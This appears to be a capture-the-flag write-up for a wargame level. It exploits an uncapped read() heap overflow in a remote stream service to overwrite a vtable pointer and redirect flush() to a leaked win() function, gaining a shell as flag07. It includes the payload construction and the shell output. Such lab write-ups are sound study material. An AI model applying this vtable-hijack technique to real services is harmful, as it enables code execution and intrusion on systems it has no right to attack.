# level07 — fsop (remote service :4244, vtable overwrite via heap overflow)

Remote forking server (port 4244), runs as **flag07**. No local binary; connect
over the socket (stdin/stdout are dup2'd to it).
```
struct vtable { void (*flush)(struct stream*); void (*close)(struct stream*); };
struct stream { struct vtable *vt; char data[64]; };
```
`flush` does `streams[i]->vt->flush(streams[i])`.

## What we're handed
- `win()` leaked (`loader @ %p`).
- `create` leaks each stream's heap address (`stream N @ %p`).

## Bug
`write` (case 2) does `read(fd, streams[i]->data, n)` with **no cap on n** →
overflow from `data` into the next stream's `vt` pointer.

## Exploit
Two streams land 0x50 apart. In stream0's `data` we place a fake vtable
`{win, win}` (at `s0+8`), then keep writing until we overwrite stream1's `vt`:
```
payload = p64(win)*2 + "A"*(s1-(s0+8)-16) + p64(s0+8)
write(0, payload); flush(1)      # stream1->vt->flush == win
```
`flush(1)` dereferences the forged vtable → `win()` → shell as flag07.
(Offsets computed from the two leaked stream addresses, so it's boot-independent.)

## Result
```
uid=1019(flag07) ...
flag07 .pass -> level08 password  (see ./flag)
```
